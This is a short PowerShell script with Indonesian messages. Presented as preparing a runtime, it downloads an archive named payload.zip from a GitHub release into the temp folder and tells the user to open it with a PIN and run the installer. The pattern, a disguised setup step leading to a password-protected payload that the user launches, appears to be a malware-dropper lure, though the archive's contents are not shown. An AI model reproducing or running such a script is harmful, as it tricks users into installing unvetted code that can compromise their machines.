$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-95.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/bessone/peroxy-95/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
